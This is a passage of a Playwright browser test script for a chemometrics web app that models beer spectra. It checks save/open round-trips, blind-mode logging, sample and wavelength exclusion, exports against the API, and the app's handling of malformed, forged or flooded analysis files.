reopened.on("pageerror", (error) => errors.push(`reopen: ${error.message}`));
await reopened.goto(`${origin}/?lv=7`);
await reopened.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
await reopened.setInputFiles("#analysis-open", await saved.path());
await reopened.waitForFunction(() => /^Opened/.test(document.getElementById("file-status").textContent));
check(
  "open: a fresh browser restores every setting and every prediction matches",
  [
    /all 60 saved predictions match, largest difference 0\.0e\+0/.test(await reopened.textContent("#file-status")),
    await reopened.textContent("#tile-lv"),
    await reopened.evaluate(() => {
      const s = globalThis.patworksPage.state();
      return [s.preprocess, s.from, s.to, s.cvMethod, s.seed];
    }),
    await reopened.inputValue("#script"),
  ],
  [true, "5", ["none", 1100, 1328, "kfold", 123], 'print("saved script")'],
);
check("open: the opened script is not run", await reopened.textContent("#script-output"), "");
// Malformed and hostile files: refused or cleaned, never an exception.
const odd = async (name, content) => {
  await reopened.setInputFiles("#analysis-open", { name, mimeType: "application/json", buffer: Buffer.from(content) });
  await reopened.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), name);
  return reopened.textContent("#file-status");
};
check("open: a file that is not JSON is refused", /not a saved analysis \(not JSON\)/.test(await odd("junk.json", "{nope")), true);
const hostile = { ...savedJson, selected: "T999", settings: { ...savedJson.settings, cvMethod: ["kfold"], pcX: 99 } };
check(
  "open: invalid fields are ignored and named",
  /Ignored as invalid: cvMethod, pcX, selected/.test(await odd("hostile.json", JSON.stringify(hostile))),
  true,
);
await reopenContext.close();

// A blind session: opening a file saved without blind mode keeps the test set hidden.
const guardContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const guard = await guardContext.newPage();
guard.on("pageerror", (error) => errors.push(`guard: ${error.message}`));
await guard.goto(`${origin}/?lv=4`);
await guard.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
await guard.locator("#script-run").tap();
await guard.waitForFunction(() => /^Done/.test(document.getElementById("script-status").textContent));
await guard.locator("#blind").check();
check("blind: ticking Blind clears script output that showed RMSEP", [await guard.textContent("#script-output"), /0\.792/.test(await guard.textContent("body"))], ["", false]);
await guard.reload();
await guard.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
check("blind: Blind (without ?blind=1) survives a reload", [await guard.textContent("#tile-rmsep"), await guard.isChecked("#blind")], ["hidden", true]);
await guard.setInputFiles("#analysis-open", await saved.path());
await guard.waitForFunction(() => /^Opened/.test(document.getElementById("file-status").textContent));
check(
  "blind: opening a file saved without blind mode keeps the test set hidden",
  [await guard.textContent("#tile-rmsep"), /stays blind here/.test(await guard.textContent("#file-status"))],
  ["hidden", true],
);
await guard.locator("#blind").uncheck();
await guard.selectOption("#lv", "6");
const guardLog = await guard.$$eval("#blind-status li", (items) => items.map((item) => item.textContent));
check(
  "blind: switching off without a lock is not labelled as after locking",
  [guardLog.some((t) => /blind mode switched off/.test(t)), guardLog.some((t) => /seen after locking/.test(t)), guardLog.some((t) => /6 LV.*seen without locking/.test(t))],
  [true, false, true],
);
await guardContext.close();
await scriptContext.close();

// ------------------------------------------------------------------
// Curation: exclude a calibration beer (with a reason) and a range of
// wavelengths, restore them; the generated script reproduces the page with
// the exclusions; every export is parsed and checked against the page and,
// where the public API computes the same thing, against the API; the
// exclusions round-trip through Save/Open and a reload; a file saved by the
// live version before curation (tools/fixtures/page) still opens.
/** RFC 4180 rows of a CSV text (quoted cells, doubled quotes). */
const parseCsv = (text) => {
  const rows = [];
  let row = [];
  let cell = "";
  let quoted = false;
  for (let i = 0; i < text.length; i++) {
    const c = text[i];
    if (quoted) {
      if (c === '"' && text[i + 1] === '"') (cell += '"'), i++;
      else if (c === '"') quoted = false;
      else cell += c;
    } else if (c === '"') quoted = true;
    else if (c === ",") row.push(cell), (cell = "");
    else if (c === "\n") row.push(cell), rows.push(row), (row = []), (cell = "");
    else cell += c;
  }
  if (cell !== "" || row.length) row.push(cell), rows.push(row);
  const [header, ...body] = rows;
  return { header, rows: body, records: body.map((cells) => Object.fromEntries(header.map((h, k) => [h, cells[k]]))) };
};
/** Every numeric cell is written as the shortest text that reads back as the same number. */
const shortest = (table, columns) => table.records.every((r) => columns.every((c) => r[c] === "" || String(Number(r[c])) === r[c]));
const worstOf = (pairs) => pairs.reduce((m, [a, b]) => Math.max(m, Math.abs(a - b)), 0);
const relWorst = (pairs) => pairs.reduce((m, [a, b]) => Math.max(m, Math.abs(a - b) / Math.max(1e-300, Math.abs(b))), 0);

const curContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const cur = await curContext.newPage();
cur.on("console", (message) => message.type() === "error" && errors.push(`curation: ${message.text()}`));
cur.on("pageerror", (error) => errors.push(`curation: ${error.message}`));
cur.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
await cur.goto(`${origin}/?lv=4`);
await cur.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
const curTap = async (chart, set, index) => {
  const point = await targetOf(cur, chart, set, index);
  await cur.touchscreen.tap(point.x, point.y);
  return cur.evaluate(() => globalThis.patworksPage.state().selected);
};
check("curation: a test beer offers no Exclude", [await curTap("residuals", "test", 1).then((s) => s?.set), await cur.isVisible("#exclude-sample")], ["test", false]);
check("curation: tapping C7 in predicted vs measured offers Exclude", [await curTap("predicted", "cal", 6), await cur.isVisible("#exclude-sample")], [{ set: "cal", index: 6 }, true]);
check("curation: tapping C12 in the outlier panel offers Exclude", [await curTap("outliers", "cal", 11), await cur.isVisible("#exclude-sample")], [{ set: "cal", index: 11 }, true]);
const reason = 'odd spectrum, "drift"';
await cur.locator("#exclude-reason").fill(reason);
await cur.locator("#exclude-sample").tap();
const curNumbers = () => cur.evaluate(() => globalThis.patworksPage.numbers());
let n12 = await curNumbers();
check(
  "curation: C12 excluded: 39 rows cross-validated, C12 predicted as a new sample, the tile and the bar say so",
  [n12.outOfFold.length, n12.excludedIds, n12.excludedPredictions.length, Number.isFinite(n12.excludedPredictions[0]), await cur.textContent("#tile-rmsecv-note"),
    /C12 \(calibration source row 12, excluded from calibration: “odd spectrum, "drift"”\): measured 10\.59 % Plato, predicted [\d.]+ as a new sample by the 4-LV model of the other 39, residual/.test(await cur.textContent("#selection-text"))],
  [39, ["C12"], 1, true, "% Plato, 5 venetian blinds, 1 excluded", true],
);
check("curation: the RMSECV changes (C12 no longer cross-validated)", (await cur.textContent("#tile-rmsecv")) !== "1.186", true);
check("curation: Restore is offered for the excluded beer", [await cur.isVisible("#restore-sample"), await cur.isVisible("#exclude-sample")], [true, false]);
check(
  "curation: the panel lists C12 with its reason, and the log has one entry",
  [await cur.locator("#curation-list li").count(), /C12.*odd spectrum, "drift"/.test(await cur.textContent("#curation-list")), await cur.locator("#curation-log li").count()],
  [1, true, 1],
);
// Exclude 1380-1520 nm by dragging across the spectra in Exclude mode.
await cur.locator('label[for="drag-exclude"]').tap();
await cur.locator("#chart-spectra").scrollIntoViewIfNeeded();
const fromPx = await cur.evaluate(() => globalThis.patworksPage.at("spectra", 1380, 0.3));
const toPx = await cur.evaluate(() => globalThis.patworksPage.at("spectra", 1520, 0.3));
await cur.mouse.move(fromPx.x, fromPx.y);
await cur.mouse.down();
await cur.mouse.move(toPx.x, toPx.y, { steps: 6 });
await cur.mouse.up();
const ranges = (await cur.evaluate(() => globalThis.patworksPage.state())).excludedRanges;
check(
  "curation: a drag in Exclude mode excludes those wavelengths, not the window",
  [ranges.length, Math.abs(ranges[0][0] - 1380) <= 2 && Math.abs(ranges[0][1] - 1520) <= 2, await cur.inputValue("#window-from"), await cur.inputValue("#window-to")],
  [1, true, "400", "2250"],
);
const curCode = await cur.textContent("#code");
check(
  "curation: the code lists the excluded beer and selects the kept ranges after SNV",
  [/const excluded = \[\n  \{ id: "C12", reason: "odd spectrum, \\"drift\\"" \},\n\];/.test(curCode), /pw\.snv\(\), pw\.selectRange\(\{ ranges: \[\[400, \d+\], \[\d+, 2250\]\] \}\), pw\.pls/.test(curCode)],
  [true, true],
);
await cur.locator("#code-panel summary").tap();
await cur.locator("#code-run").tap();
await cur.waitForFunction(() => /results/.test(document.getElementById("code-status").textContent));
check("curation: Run it here reproduces the curated model", /^Same results: 39 cross-validation, 1 excluded and 20 test predictions/.test(await cur.textContent("#code-status")), true);
// The generated script, executed as text, against every number on the page.
n12 = await curNumbers();
const curRun = await cur.evaluate(async (text) => {
  const AsyncFunction = (async () => {}).constructor;
  const { cv, evaluation, excludedPredictions } = await new AsyncFunction(text.replace(/\n\(\{ cv, evaluation, excludedPredictions \}\);$/, "\nreturn { cv, evaluation, excludedPredictions };"))();
  return { rmsecv: cv.rmse, rmsep: evaluation.rmse, oof: Array.from(cv.predictions.values), test: evaluation.rows.map((r) => r.predicted), out: excludedPredictions.map((e) => e.predicted), outIds: excludedPredictions.map((e) => e.id) };
}, curCode);
const curWorst = worstOf([[curRun.rmsecv, n12.rmsecv], [curRun.rmsep, n12.rmsep], ...curRun.oof.map((v, i) => [v, n12.outOfFold[i]]), ...curRun.test.map((v, i) => [v, n12.testPredictions[i]]), ...curRun.out.map((v, i) => [v, n12.excludedPredictions[i]])]);
check(
  `curation: the generated script reproduces every page number with the exclusions (largest difference ${curWorst.toExponential(1)})`,
  [curRun.oof.length, curRun.test.length, curRun.outIds, curWorst <= 1e-12],
  [39, 20, ["C12"], true],
);
// The same script in the script cell (a worker).
await cur.locator("#script-insert").tap();
await cur.fill("#script", (await cur.inputValue("#script")) + "\nprint(JSON.stringify({ oof: Array.from(cv.predictions.values), out: excludedPredictions.map((e) => e.predicted) }));");
await cur.locator("#script-run").tap();
await cur.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 30000 });
const cellOut = JSON.parse((await cur.locator("#script-output pre").allTextContents()).slice(-1)[0]);
check(
  "curation: …and in the script cell",
  worstOf([...cellOut.oof.map((v, i) => [v, n12.outOfFold[i]]), ...cellOut.out.map((v, i) => [v, n12.excludedPredictions[i]])]) <= 1e-12 && cellOut.oof.length === 39,
  true,
);

// Exports: each file parsed and checked against the page's numbers.
await cur.locator("#export-panel summary").tap();
const exported = async (kind) => {
  const [file] = await Promise.all([cur.waitForEvent("download"), cur.locator(`button[data-export="${kind}"]`).tap()]);
  return { name: file.suggestedFilename(), text: await readFile(await file.path(), "utf8") };
};
const details = await cur.evaluate(() => globalThis.patworksPage.details());
const ids60 = n12.ids;
// The same model through the public API: diagnostics, coefficients and VIP.
const api = await cur.evaluate(async ([from, to, kept]) => {
  const pw = await import("./patworks.js");
  const beer = (await pw.datasets.load("beer")).window(from, to);
  const calibration = beer.role("calibration");
  const cal = calibration.select(calibration.ids.filter((id) => id !== "C12"));
  const fitted = await pw.pipeline(pw.snv(), pw.selectRange({ ranges: kept }), pw.pls({ components: 4, scale: false })).fit(cal);
  const own = await fitted.diagnostics();
  const others = await fitted.diagnostics(beer.select([...beer.role("test").ids, "C12"]));
  const vip = await fitted.vip();
  const out = { own: own.rows, others: others.rows, limits: own.limits, coef: Array.from(fitted.coef), intercept: fitted.intercept, vip: Array.from(vip.scores), axis: Array.from(fitted.outputAxis), columns: fitted.keptColumns.slice() };
  fitted.dispose();
  return out;
}, [400, 2250, JSON.parse(/selectRange\(\{ ranges: (\[\[.*?\]\]) \}\)/.exec(curCode)[1])]);
const apiRow = (id) => api.own.find((r) => r.id === id) ?? api.others.find((r) => r.id === id);

const predictions = parseCsv((await exported("predictions")).text);
const recordOf = (table, id) => table.records.find((r) => r.id === id);
const c12 = recordOf(predictions, "C12");
const c1 = recordOf(predictions, "C1");
const t2row = recordOf(predictions, "T2");
check(
  "export predictions: 60 rows, 17 columns, beer's nine first, then exclusion and T²/Q columns",
  [predictions.rows.length, predictions.header.join(",")],
  [60, "id,role,source_row,fold,measured_pct_plato,predicted_pct_plato,prediction,residual_pct_plato,share_of_test_sse,excluded,exclusion_reason,t2,t2_limit,t2_beyond,q,q_limit,q_beyond"],
);
check(
  "export predictions: C12 is excluded, with its reason (quoted), predicted as a new sample",
  [c12.excluded, c12.exclusion_reason, c12.prediction, c12.fold, Number(c12.predicted_pct_plato) === n12.excludedPredictions[0], Number(c12.residual_pct_plato) === n12.excludedPredictions[0] - details.y[11]],
  ["1", reason, "new sample", "", true, true],
);
const calRecords = predictions.records.filter((r) => r.role === "calibration" && r.excluded === "0");
check(
  "export predictions: every number equals the page's, at full precision (shortest round-trip)",
  [
    worstOf(calRecords.map((r, k) => [Number(r.predicted_pct_plato), n12.outOfFold[k]])),
    worstOf(predictions.records.filter((r) => r.role === "test").map((r, k) => [Number(r.predicted_pct_plato), n12.testPredictions[k]])),
    worstOf(predictions.records.map((r, k) => [Number(r.t2), k < 40 ? details.outliers.t2[k] : details.outliers.t2Test[k - 40]])),
    worstOf(predictions.records.map((r, k) => [Number(r.q), k < 40 ? details.outliers.q[k] : details.outliers.qTest[k - 40]])),
    shortest(predictions, ["measured_pct_plato", "predicted_pct_plato", "residual_pct_plato", "share_of_test_sse", "t2", "t2_limit", "q", "q_limit"]),
    c1.fold, c1.prediction, t2row.prediction,
    Math.abs(predictions.records.filter((r) => r.role === "test").reduce((t, r) => t + Number(r.share_of_test_sse), 0) - 1) < 1e-12,
  ],
  [0, 0, 0, 0, true, "1", "cross-validation", "external", true],
);
check(
  "export predictions: T² limits per cohort (calibration rows, new rows) and the flags agree with them",
  [
    Number(c1.t2_limit) === details.outliers.limits.t2Calibration,
    Number(c12.t2_limit) === details.outliers.limits.t2 && Number(t2row.t2_limit) === details.outliers.limits.t2,
    predictions.records.every((r) => r.t2_beyond === (Number(r.t2) > Number(r.t2_limit) ? "1" : "0") && r.q_beyond === (Number(r.q) > Number(r.q_limit) ? "1" : "0")),
  ],
  [true, true, true],
);
const outlierTable = parseCsv((await exported("outliers")).text);
const outlierApiWorst = relWorst(outlierTable.records.flatMap((r) => {
  const a = apiRow(r.id);
  return [[Number(r.t2), a.t2], [Number(r.q), a.q], [Number(r.dmodx), a.dmodx], [Number(r.t2_ratio), a.t2Ratio], [Number(r.q_ratio), a.qRatio]];
}));
check(
  `export outliers: 60 rows; T², Q, DModX and ratios equal the API's diagnostics (calibration rows as the model's own, C12 and the test set as new samples; largest relative difference ${outlierApiWorst.toExponential(1)})`,
  [outlierTable.rows.length, outlierTable.header.join(","), recordOf(outlierTable, "C12").cohort, recordOf(outlierTable, "C1").cohort, recordOf(outlierTable, "T1").cohort, outlierApiWorst <= 1e-9, shortest(outlierTable, ["t2", "t2_limit", "t2_ratio", "q", "q_limit", "q_ratio", "dmodx", "dmodx_limit", "dmodx_ratio"])],
  [60, "id,role,excluded,cohort,t2,t2_limit,t2_ratio,q,q_limit,q_ratio,dmodx,dmodx_limit,dmodx_ratio,beyond_limit", "new", "calibration", "new", true, true],
);
check(
  "export outliers: the limits are the API's",
  relWorst([[Number(recordOf(outlierTable, "C1").t2_limit), api.limits.t2Calibration], [Number(recordOf(outlierTable, "T1").t2_limit), api.limits.t2], [Number(recordOf(outlierTable, "C1").q_limit), api.limits.q], [Number(recordOf(outlierTable, "C1").dmodx_limit), api.limits.dmodx]]) <= 1e-12,
  true,
);
const coefficients = parseCsv((await exported("coefficients")).text);
const coefWorst = worstOf(coefficients.records.map((r, j) => [Number(r.coefficient), api.coef[j]]));
const vipWorst = worstOf(coefficients.records.map((r, j) => [Number(r.vip), api.vip[j]]));
check(
  `export coefficients and VIP: one row per wavelength the model uses, equal to fitted.coef, fitted.intercept and fitted.vip() (largest differences ${coefWorst.toExponential(1)}, ${vipWorst.toExponential(1)})`,
  [
    coefficients.header.join(","), coefficients.rows.length === api.coef.length,
    coefficients.records.every((r, j) => Number(r.wavelength_nm) === api.axis[j] && Number(r.source_column) === api.columns[j] + 1),
    coefWorst <= 1e-9, vipWorst <= 1e-9, Math.abs(Number(coefficients.records[0].intercept) - api.intercept) <= 1e-9,
    coefficients.records.every((r) => Number(r.coefficient) === details.coef[coefficients.records.indexOf(r)]),
    coefficients.records.every((r) => r.vip_above_1 === (Number(r.vip) > 1 ? "1" : "0")),
    coefficients.records.some((r) => Number(r.wavelength_nm) > 1380 && Number(r.wavelength_nm) < 1520),
    shortest(coefficients, ["wavelength_nm", "coefficient", "vip", "intercept"]),
  ],
  ["wavelength_nm,source_column,coefficient,vip,vip_above_1,intercept", true, true, true, true, true, true, true, false, true],
);
const scoresTable = parseCsv((await exported("pca-scores")).text);
const loadingsTable = parseCsv((await exported("pca-loadings")).text);
const k = details.pca.numComponents;
const pcs = Array.from({ length: k }, (_, a) => `pc${a + 1}`);
// Independently: SNV of the 400-2250 nm beer spectra, the excluded wavelengths
// removed, centred on the exported mean, times the exported loadings.
const beerJson = JSON.parse(readFileSync(join(web, "data/beer.json"), "utf8"));
const keptColumns = coefficients.records.map((r) => Number(r.source_column) - 1);
const snvRow = (x) => {
  const m = x.reduce((t, v) => t + v, 0) / x.length;
  const sd = Math.sqrt(x.reduce((t, v) => t + (v - m) ** 2, 0) / x.length);
  return x.map((v) => (v - m) / sd);
};
const projected = (x) => {
  const z = snvRow(x);
  return pcs.map((pc) => loadingsTable.records.reduce((t, r, j) => t + (z[keptColumns[j]] - Number(r.mean)) * Number(r[pc]), 0));
};
const scoreScale = Math.max(...scoresTable.records.flatMap((r) => pcs.map((pc) => Math.abs(Number(r[pc])))));
const projectedWorst = scoresTable.records.reduce((m, r, i) => {
  const x = i < 40 ? beerJson.calibration.X[i] : beerJson.test.X[i - 40];
  return Math.max(m, ...projected(x).map((v, a) => Math.abs(v - Number(r[pcs[a]])) / scoreScale));
}, 0);
check(
  `export PCA: scores of all 60 rows (C12 projected) equal SNV spectra centred on the exported mean times the exported loadings (largest relative difference ${projectedWorst.toExponential(1)})`,
  [
    scoresTable.header.join(","), loadingsTable.header.join(","), scoresTable.rows.length, loadingsTable.rows.length === coefficients.rows.length,
    recordOf(scoresTable, "C12").cohort, projectedWorst <= 1e-10,
    worstOf(scoresTable.records.flatMap((r, i) => pcs.map((pc, a) => [Number(r[pc]), i < 40 ? details.pca.scores[i * k + a] : details.pca.testScores[(i - 40) * k + a]]))),
    shortest(scoresTable, [...pcs, "t2", "q"]) && shortest(loadingsTable, ["mean", ...pcs]),
  ],
  [`id,role,excluded,cohort,${pcs.join(",")},t2,q`, `wavelength_nm,source_column,mean,${pcs.join(",")}`, 60, true, "new", true, 0, true],
);
const recipeFile = await exported("recipe");
const recipeJson = JSON.parse(recipeFile.text);
check(
  "export recipe: JSON with the excluded beer, the kept ranges as a RangeSelector step and 39 cross-validated rows",
  [recipeFile.name.endsWith("-recipe.json"), recipeJson.selection.excluded, recipeJson.steps.map((s) => s.op), recipeJson.validation.rows, recipeJson.input.excludedRanges.length],
  [true, [{ id: "C12", reason }], ["snv", "RangeSelector", "pls1"], 39, 1],
);
check(
  "export: file names carry the settings and the curation",
  (await exported("outliers")).name.startsWith("patworks-beer-snv-4lv-400-2250nm-venetian5-excluded1-variables"),
  true,
);

// Save, reload (the curation is kept per study), restore, open the file again.
const [curSaved] = await Promise.all([cur.waitForEvent("download"), cur.locator("#analysis-save").tap()]);
const curJson = JSON.parse(await readFile(await curSaved.path(), "utf8"));
check(
  "save: a curated analysis is version 2, with the exclusions, the log and the excluded predictions",
  [curJson.version, curJson.settings.excluded.map((e) => [e.id, e.reason]), curJson.settings.excludedRanges.length, curJson.curation.log.length, curJson.results.outOfFoldPredictions.length, curJson.results.excludedIds, curJson.results.excludedPredictions.length],
  [2, [["C12", reason]], 1, 2, 39, ["C12"], 1],
);
await cur.reload();
await cur.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
await idle(cur);
check(
  "curation: the exclusions and the log survive a reload",
  [(await curNumbers()).excludedIds, (await cur.evaluate(() => globalThis.patworksPage.state())).excludedRanges.length, await cur.locator("#curation-log li").count()],
  [["C12"], 1, 2],
);
await cur.locator("#curation-list button.row-id").first().tap();
await cur.locator("#restore-sample").tap();
await cur.locator('#curation-list button[aria-label^="Restore 1"]').tap();
await cur.selectOption("#lv", "4");
check(
  "curation: restoring both gives Appendix A2 again; the log keeps all four decisions",
  [await cur.textContent("#tile-rmsecv"), await cur.textContent("#tile-rmsep"), (await curNumbers()).excludedIds, await cur.locator("#curation-log li").count(), /Nothing excluded/.test(await cur.textContent("#curation"))],
  ["1.186", "0.792", [], 4, true],
);
await cur.setInputFiles("#analysis-open", await curSaved.path());
await cur.waitForFunction(() => /^Opened/.test(document.getElementById("file-status").textContent));
check(
  "open: the curated analysis comes back, every saved prediction matching",
  [/all 60 saved predictions match.*Excluded from calibration, as saved: C12\./.test(await cur.textContent("#file-status")), (await curNumbers()).excludedIds, (await cur.evaluate(() => globalThis.patworksPage.state())).excludedRanges.length],
  [true, ["C12"], 1],
);
// A file saved by the live version before curation existed (version 1).
await cur.setInputFiles("#analysis-open", join(root, "tools/fixtures/page/beer-analysis-v1.json"));
await cur.waitForFunction(() => /^Opened beer-analysis-v1/.test(document.getElementById("file-status").textContent));
check(
  "open: a version-1 file of the live version opens, all 60 predictions match, and it replaces the exclusions on screen",
  [
    /^Opened beer-analysis-v1\.json: all 60 saved predictions match, largest difference .*Opening it changed the curation, as logged: restored C12, restored 13\d\d–15\d\d nm\./.test(await cur.textContent("#file-status")),
    (await curNumbers()).excludedIds,
    await cur.evaluate(() => { const s = globalThis.patworksPage.state(); return [s.preprocess, s.from, s.to, s.lv, s.excludedRanges.length]; }),
    await cur.inputValue("#script"),
  ],
  [true, [], ["msc", 1100, 1600, 5, 0], 'print("saved by the live version")'],
);
const hostileCuration = { ...curJson, settings: { ...curJson.settings, excluded: [{ id: "C999" }, { id: "C3", reason: "a\u2028b\u0000c" }] } };
await cur.setInputFiles("#analysis-open", { name: "hostile-curation.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(hostileCuration)) });
await cur.waitForFunction(() => /hostile-curation/.test(document.getElementById("file-status").textContent));
check(
  "open: an unknown excluded id is ignored and named; a reason loses its line and control characters",
  [/Ignored as invalid: excluded \(C999\)/.test(await cur.textContent("#file-status")), (await cur.evaluate(() => globalThis.patworksPage.state())).excluded.map((e) => e.reason)],
  [true, ["a b c"]],
);
await curContext.close();

// Blind mode and curation: an exclusion decided while blind is not an
// exposure; one decided after the test results were seen is logged in the
// blind-mode log (and kept across a reload), and so is a restore after
// "Blind again", since the results had been seen.
const blindCurContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const bc = await blindCurContext.newPage();
bc.on("pageerror", (error) => errors.push(`blind curation: ${error.message}`));
await bc.goto(`${origin}/?blind=1&lv=4`);
await bc.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
const bcSelect = async (index) => {
  const point = await targetOf(bc, "predicted", "cal", index);
  await bc.touchscreen.tap(point.x, point.y);
};
await bcSelect(4);
await bc.locator("#exclude-sample").tap();
const blindLog = () => bc.$$eval("#blind-status li", (items) => items.map((item) => item.textContent));
check(
  "blind: excluding C5 while blind is not an exposure, and the curation log says the test results were unseen",
  [(await blindLog()).length, /C5 excluded, [^;]*$/.test(await bc.textContent("#curation-log li")), await bc.textContent("#tile-rmsep")],
  [0, true, "hidden"],
);
await lockByTap(bc);
await bcSelect(6);
await bc.locator("#exclude-reason").fill("after the test set");
await bc.locator("#exclude-sample").tap();
let bcLog = await blindLog();
check(
  "blind: excluding C7 after the lock is in the blind-mode log, then the new model as seen after locking",
  [
    bcLog.length,
    /^SNV, 400–2250 nm, 4 LV, venetian blinds \(5 folds\), without C5: locked/.test(bcLog[0]),
    /without C5; excluded C7 \(“after the test set”\): sample excluded after test results were seen/.test(bcLog[1]),
    /without C5, C7: seen after locking/.test(bcLog[2]),
    /C7 excluded \(“after the test set”\).*; test results had been seen/.test((await bc.$$eval("#curation-log li", (items) => items.map((i) => i.textContent)))[1]),
  ],
  [3, true, true, true, true],
);
await bc.locator("#reblind").tap();
await bc.locator('#curation-list button[aria-label="Restore C7 to the calibration"]').tap();
bcLog = await blindLog();
check("blind: restoring C7 while blind again is logged too (the results had been seen)", /restored C7: sample restored after test results were seen/.test(bcLog[bcLog.length - 1]), true);
await bc.locator("#code-panel summary").tap();
check(
  "blind: the recipe's confirmation carries the curation entries",
  JSON.parse(await bc.textContent("#recipe")).confirmation.exposures.filter((e) => /after test results were seen/.test(e.how)).length,
  2,
);
await bc.reload();
await bc.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
check("blind: after a reload the log still holds both curation entries", (await blindLog()).filter((t) => /after test results were seen/.test(t)).length, 2);
await blindCurContext.close();

// ------------------------------------------------------------------
// Review findings on curation (each of these failed on 4080e9d).
const reviewContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const rv = await reviewContext.newPage();
rv.on("console", (message) => message.type() === "error" && errors.push(`review: ${message.text()}`));
rv.on("pageerror", (error) => errors.push(`review: ${error.message}`));
rv.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
const ready = async (target, url) => {
  await target.goto(url);
  await target.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(target);
};
const tapIn = async (target, chart, set, index) => {
  const point = await targetOf(target, chart, set, index);
  await target.touchscreen.tap(point.x, point.y);
};
// Every entry of a log: long logs show a page of their entries at a time.
// Every line of a log as the page writes it (a long log draws only the rows in view).
const curationLines = (target) => target.evaluate(() => globalThis.patworksPage.logLines("curation"));
const blindLines = (target) => target.evaluate(() => globalThis.patworksPage.logLines("blind"));
// The page asks in a dialog of its own (never a blocking one): answer it.
const answer = async (target, yes = true) => {
  await target.locator("#ask[open]").waitFor({ timeout: 30000 });
  await target.locator(yes ? "#ask-yes" : "#ask-no").click();
  await idle(target);
};
const openIn = async (target, name, json, { answer: reply } = {}) => {
  await target.evaluate(() => (document.getElementById("file-status").textContent = ""));
  await target.setInputFiles("#analysis-open", { name, mimeType: "application/json", buffer: Buffer.from(JSON.stringify(json)) });
  if (reply !== undefined) await answer(target, reply);
  await target.waitForFunction(() => document.getElementById("file-status").textContent !== "", null, { timeout: 30000 });
  await idle(target);
  return target.textContent("#file-status");
};
const saveFrom = async (target) => {
  const [file] = await Promise.all([target.waitForEvent("download"), target.locator("#analysis-save").tap()]);
  return JSON.parse(await readFile(await file.path(), "utf8"));
};

// 1, 2, 3: a file never rewrites or displaces this browser's log entries,
// and the exclusions it changes are logged.
await ready(rv, `${origin}/?blind=1&lv=4`);
await lockByTap(rv);
await rv.locator("#curation-form-panel summary").tap();
await rv.selectOption("#exclude-id", "C7");
await rv.fill("#exclude-id-reason", "after the test set");
await rv.locator("#exclude-id-reason").press("Enter");
check(
  "review 14: the keyboard route excludes C7 (an id list and a reason, Enter)",
  [(await rv.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, (await curationLines(rv))[0]?.includes("after the test set")],
  [["C7"], true],
);
const genuine = await saveFrom(rv);
const genuineCuration = (await curationLines(rv))[0];
const genuineBlind = (await blindLines(rv)).find((t) => /sample excluded after test results were seen/.test(t));
const forged = structuredClone(genuine);
forged.curation.log[0] = { ...forged.curation.log[0], testSeen: false, reason: "decided before unblinding" };
const forgedExposure = forged.blind.exposures.find((e) => /sample excluded after/.test(e.how));
check("review 14: ... and the saved file holds its blind-mode entry", forgedExposure ? "held" : await blindReport(rv), "held");
forgedExposure.model = "SNV, 400–2250 nm, 4 LV; nothing excluded";
const forgedStatus = await openIn(rv, "forged.json", forged);
const afterForge = await curationLines(rv);
const blindAfterForge = await blindLines(rv);
check(
  "review 1: a file cannot rewrite a held entry: this browser's C7 entry and blind entry stay; the file's versions are added beside them, marked",
  [
    afterForge.includes(genuineCuration),
    afterForge.some((t) => /decided before unblinding.*from forged\.json;.* differs from this browser's entry/.test(t)),
    blindAfterForge.includes(genuineBlind),
    blindAfterForge.some((t) => /nothing excluded: sample excluded after test results were seen.*from forged\.json;.* differs/.test(t)),
    /2 entries of its logs differ from this browser's entries of the same time/.test(forgedStatus),
    JSON.parse(await rv.evaluate(() => localStorage.getItem("patworks-online:beer:logs:v4"))).curation.some((e) => e.id === "C7" && e.testSeen === true && e.reason === "after the test set" && !e.imported),
  ],
  [true, true, true, true, true, true],
);
const flood = structuredClone(genuine);
flood.curation.log = Array.from({ length: 1000 }, (_, i) => ({ at: `2999-01-01T00:00:${String(i % 60).padStart(2, "0")}.${String(i).padStart(3, "0")}Z`, action: "restored", id: "C1", reason: "", testSeen: false }));
flood.blind.exposures = Array.from({ length: 1000 }, (_, i) => ({ at: `2999-01-01T00:00:${String(i % 60).padStart(2, "0")}.${String(i).padStart(3, "0")}Z`, how: "locked", model: `m${i}`, key: `k${i}` }));
const floodStatus = await openIn(rv, "flood.json", flood);
check(
  "review 2: future-dated entries are taken, marked as dated ahead, and push nothing out of either log",
  [
    /^Opened flood\.json/.test(floodStatus),
    (await curationLines(rv)).includes(genuineCuration),
    (await blindLines(rv)).includes(genuineBlind),
    (await curationLines(rv)).filter((t) => /from flood\.json; dated ahead of this device's clock\)/.test(t)).length,
    (await blindLines(rv)).filter((t) => /from flood\.json; dated ahead of this device's clock\)/.test(t)).length,
  ],
  [true, true, true, 1000, 1000],
);
const past = structuredClone(genuine);
past.curation.log = Array.from({ length: 1500 }, (_, i) => ({ at: new Date(Date.UTC(2020, 0, 1) + i * 1000).toISOString(), action: "restored", id: "C1", reason: "", testSeen: false }));
const pastStatus = await openIn(rv, "past.json", past);
check(
  "review 2: a file with 1500 entries is taken whole (no count limit); every entry of this browser stays",
  [/^Opened past\.json/.test(pastStatus), (await curationLines(rv)).filter((t) => /from past\.json/.test(t)).length, (await curationLines(rv)).includes(genuineCuration)],
  [true, 1500, true],
);
const widened = structuredClone(genuine);
widened.settings.excluded = [...widened.settings.excluded, { id: "C20", reason: "colleague's" }];
widened.curation.log = [];
delete widened.results.excludedIds;
delete widened.results.excludedPredictions;
